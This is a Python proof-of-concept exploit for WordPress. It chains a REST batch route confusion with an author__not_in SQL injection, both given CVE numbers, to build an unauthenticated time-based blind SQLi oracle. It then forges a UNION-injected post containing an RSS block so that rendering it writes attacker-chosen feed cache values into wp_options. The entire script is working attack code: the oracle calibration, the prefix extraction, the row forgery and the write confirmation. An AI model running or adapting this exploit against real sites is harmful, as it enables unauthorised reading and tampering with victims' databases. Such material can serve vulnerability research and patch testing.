#!/usr/bin/env python3
"""
PoC: WordPress render-time write primitive #2 -- RSS block feed cache.

Chain front door (unauthenticated):
  CVE-2026-63030  REST /batch/v1 route confusion  ->  a GET runs under posts::get_items()
  CVE-2026-60137  WP_Query author__not_in SQLi     ->  "UNION ALL SELECT <fake row>" forgery

We forge a `wp_posts` row whose post_content is a core RSS block:
    <!-- wp:rss {"feedURL":"<url>"} /-->
When WordPress renders that fake post during an unauthenticated `GET /wp/v2/posts`,
render_block_core_rss() (wp-includes/blocks/rss.php) calls fetch_feed($feedURL). SimplePie
persists the fetched feed through WP_Feed_Cache_Transient::save()
(wp-includes/class-wp-feed-cache-transient.php:88) as two site-transients:

    _site_transient_feed_<md5(feedURL)>        (the feed body -- attacker-served, so ours)
    _site_transient_feed_mod_<md5(feedURL)>    (fetch timestamp)

Stock WP sets no custom useragent/timeout, so the SimplePie cache filename is exactly
md5(feedURL): the option name is fully predictable AND the stored value is whatever the
attacker's URL returns. This is the strongest general write primitive (attacker controls
both key and value), though it writes to wp_options rather than creating a post row.

This PoC points feedURL at the target's own RSS feed so the fetch always succeeds locally.

    ./rss_feed_cache_poc.py http://127.0.0.1:8182

Authorised testing only.
"""
import argparse, hashlib, json, secrets, statistics, sys, time
import urllib.parse, urllib.request

PRIMER = "http://:"                     # wp_parse_url() rejects it -> triggers the desync
SIZE_ATTRS = 'a:2:{s:5:"width";s:3:"500";s:6:"height";s:3:"750";}'


def _q(p): return urllib.parse.urlencode(p)


class Oracle:
    """Batch-confusion transport + adaptive blind-boolean SQLi oracle."""
    def __init__(self, root, timeout=30.0):
        self.root = root.rstrip("/")
        self.ep = f"{self.root}/index.php?rest_route=/batch/v1"
        self.to, self.d, self.cut, self.mar = timeout, 0.35, None, None

    def fire(self, steps, wait=None):
        env = {"requests": [
            {"method": "POST", "path": PRIMER},
            {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": steps}},
            {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
        req = urllib.request.Request(self.ep, data=json.dumps(env).encode(),
            method="POST", headers={"Content-Type": "application/json"})
        with urllib.request.urlopen(req, timeout=wait or self.to) as r:
            return r.read()

    def timed(self, cond):
        pl = f"SELECT CASE WHEN ({cond}) THEN SLEEP({self.d}) ELSE 0 END"
        t0 = time.perf_counter()
        self.fire([{"method": "GET", "path": PRIMER},
            {"method": "GET", "path": "/wp/v2/widgets?" + _q({"author_exclude": pl})},
            {"method": "GET", "path": "/wp/v2/posts"}], wait=12)
        return time.perf_counter() - t0

    def arm(self):
        for _ in range(4):
            base = [self.timed("2=3") for _ in range(5)]
            hot = [self.timed("2=2") for _ in range(3)]
            b, h = statistics.median(base), statistics.median(hot)
            noise = statistics.median(abs(x - b) for x in base)
            if h - b > max(0.06, noise * 8):
                self.cut, self.mar = (b + h) / 2, max(0.02, noise * 3)
                return b, h
            self.d *= 2
        return None

    def ask(self, cond):
        dt = self.timed(cond)
        if abs(dt - self.cut) > self.mar:
            return dt > self.cut
        return statistics.median([dt, self.timed(cond), self.timed(cond)]) > self.cut

    def largest(self, tpl, lo, hi):
        while lo < hi:
            m = (lo + hi + 1) >> 1
            lo, hi = (m, hi) if self.ask(tpl.format(m)) else (lo, m - 1)
        return lo

    def number(self, sql):
        s, span = f"COALESCE(({sql}),0)", 1
        while self.ask(f"{s}>={span}"):
            span <<= 1
        return self.largest(f"{s}>={{0}}", span >> 1, span)

    def text(self, sql, cap=64):
        s = f"COALESCE(({sql}),0x00)"
        n = self.largest(f"CHAR_LENGTH({s})>={{0}}", 0, cap)
        return "".join(chr(self.largest(
            f"ASCII(SUBSTRING({s},{i},1))>={{0}}", 32, 126)) for i in range(1, n + 1))


def blob(s): return f"0x{s.encode().hex()}" if s else "''"

_COLS = ("ID", "post_author", "post_date", "post_date_gmt", "post_content", "post_title",
    "post_excerpt", "post_status", "comment_status", "ping_status", "post_password",
    "post_name", "to_ping", "pinged", "post_modified", "post_modified_gmt",
    "post_content_filtered", "post_parent", "guid", "menu_order", "post_type",
    "post_mime_type", "comment_count")
_EPOCH = "2020-01-01 00:00:00"


def forge(**c):
    """One wp_posts row rendered as SQL literals for UNION injection."""
    d = dict(ID=0, post_author=1, post_date=_EPOCH, post_date_gmt=_EPOCH, post_content="",
        post_title="", post_excerpt="", post_status="publish", comment_status="closed",
        ping_status="closed", post_password="", post_name="", to_ping="", pinged="",
        post_modified=_EPOCH, post_modified_gmt=_EPOCH, post_content_filtered="",
        post_parent=0, guid="", menu_order=0, post_type="post", post_mime_type="",
        comment_count=0)
    d.update(c)
    return ",".join(str(d[k]) if isinstance(d[k], int) else blob(d[k]) for k in _COLS)


def render_forged(o, content, slug):
    """Forge a post carrying `content` and force WP to render it (unauthenticated)."""
    inj = "3=4 UNION ALL SELECT " + forge(post_content=content, post_title=slug,
        post_name=slug) + " -- x"
    o.fire([{"method": "GET", "path": PRIMER},
        {"method": "GET", "path": "/wp/v2/widgets?" + _q({"author_exclude": f"0) AND {inj}",
            "per_page": -1, "orderby": "none", "context": "view"})},
        {"method": "GET", "path": "/wp/v2/posts"}], wait=60)


def find_prefix(o):
    tbl = o.text("SELECT TABLE_NAME FROM information_schema.TABLES "
        "WHERE TABLE_SCHEMA=DATABASE() AND TABLE_NAME LIKE 0x255f706f737473 "
        "ORDER BY CHAR_LENGTH(TABLE_NAME),TABLE_NAME LIMIT 1")
    return tbl[:-5]


def main(argv=None):
    ap = argparse.ArgumentParser(description="PoC: RSS block feed-cache write primitive")
    ap.add_argument("url")
    ap.add_argument("--feed", help="feedURL to cache (default: target's own /?feed=rss2)")
    ap.add_argument("--timeout", type=float, default=30.0)
    ns = ap.parse_args(argv)

    o = Oracle(ns.url, ns.timeout)
    print("[*] calibrating blind SQLi oracle ...")
    cal = o.arm()
    if not cal:
        print("[-] target not vulnerable"); return 1
    print(f"[+] injectable -- baseline {cal[0]:.3f}s vs delayed {cal[1]:.3f}s")

    prefix = find_prefix(o)
    print(f"[+] table prefix: {prefix!r}")

    tok = secrets.token_hex(5)
    feed = ns.feed or f"{o.root}/?feed=rss2&nc={tok}"
    key = "_site_transient_feed_" + hashlib.md5(feed.encode()).hexdigest()
    print(f"[*] forging post with wp:rss feedURL={feed} and rendering it unauth ...")
    render_forged(o, '<!-- wp:rss {"feedURL":"%s"} /-->' % feed, f"rss_{tok}")

    print(f"[*] confirming site-transient  (predicted option_name={key}) ...")
    oid = o.number(f"SELECT option_id FROM `{prefix}options` "
        f"WHERE option_name={blob(key)} LIMIT 1")
    if oid > 0:
        vlen = o.number(f"SELECT LENGTH(option_value) FROM `{prefix}options` "
            f"WHERE option_name={blob(key)} LIMIT 1")
        print(f"[+] WROTE  {prefix}options.option_id={oid}  option_name={key}  "
              f"value={vlen} bytes (attacker-served feed body)")
        return 0
    print("[-] MISS  predicted feed transient not found"); return 1


if __name__ == "__main__":
    sys.exit(main())
